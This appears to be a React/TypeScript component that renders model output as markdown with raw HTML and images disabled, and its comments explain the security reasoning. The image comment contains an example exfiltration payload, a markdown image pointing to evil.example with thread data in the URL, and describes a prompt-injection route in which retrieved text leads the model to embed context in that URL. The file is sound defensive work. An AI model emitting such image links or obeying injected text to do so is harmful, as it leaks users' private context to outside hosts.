/**
 * Markdown rendering for model output.
 *
 * **`html: false` is a security setting, not a style preference.** Streamlit's `st.markdown`
 * escapes raw HTML by default; React with `rehype-raw` or a bare `dangerouslySetInnerHTML`
 * over unsanitised input does not. The text rendered here is model output, and the model's
 * context contains retrieved documents and user input — both treated as data, not
 * instructions, everywhere else in this codebase (`src/security.py`, `src/prompts.py`). Rendering
 * it as trusted HTML would undo that at the last step.
 *
 * With `html: false`, markdown-it escapes HTML rather than passing it through, and its
 * default `validateLink` already rejects `javascript:` and `vbscript:` URLs — so the
 * `dangerouslySetInnerHTML` below receives only markdown-it's own escaped output.
 *
 * A parity bonus worth naming: the acceptance harness grades answers through `markdown-it-py`
 * (chosen after three regex attempts failed), and `markdown-it` is the same parser. The
 * scored text and the displayed text therefore come from one implementation rather than two
 * that agree until they do not.
 */
import MarkdownIt from "markdown-it";
import { useMemo } from "react";

const md = new MarkdownIt("commonmark", {
  html: false, // never render raw HTML from model output
  linkify: false, // do not invent links the model did not write
  breaks: false,
});

/**
 * **Images are disabled, and this is the second half of the security setting.**
 *
 * `html: false` stops a raw `<img>` tag, but markdown has its OWN image syntax, and
 * `![x](https://evil.example/pixel?thread=…)` renders a real `<img>` whose request fires
 * automatically with no interaction. That is an egress channel: an injected retrieved passage
 * could induce the model to put context into such a URL, and even an innocent one leaks a
 * request to a third party from a page about someone's finances.
 *
 * The security tests originally covered the raw tag — which `html: false` already escaped —
 * and not the markdown form, which is the one that actually worked. Found in review.
 *
 * Rendered as the literal source instead of dropped, so a reader can see that something was
 * suppressed rather than wondering why the answer references a picture that is not there.
 */
md.renderer.rules.image = (tokens, idx) => {
  const token = tokens[idx]!;
  const src = token.attrGet("src") ?? "";
  const alt = token.content || "image";
  return `<span class="blocked-image" title="Images are not loaded">🚫 ${md.utils.escapeHtml(
    alt,
  )} <code>${md.utils.escapeHtml(src)}</code></span>`;
};

export function Markdown({ text }: { text: string }) {
  const html = useMemo(() => md.render(text ?? ""), [text]);
  return <div className="markdown" dangerouslySetInnerHTML={{ __html: html }} />;
}

/** Inline variant for single-line strings such as alerts. */
export function MarkdownInline({ text }: { text: string }) {
  const html = useMemo(() => md.renderInline(text ?? ""), [text]);
  return <span className="markdown-inline" dangerouslySetInnerHTML={{ __html: html }} />;
}
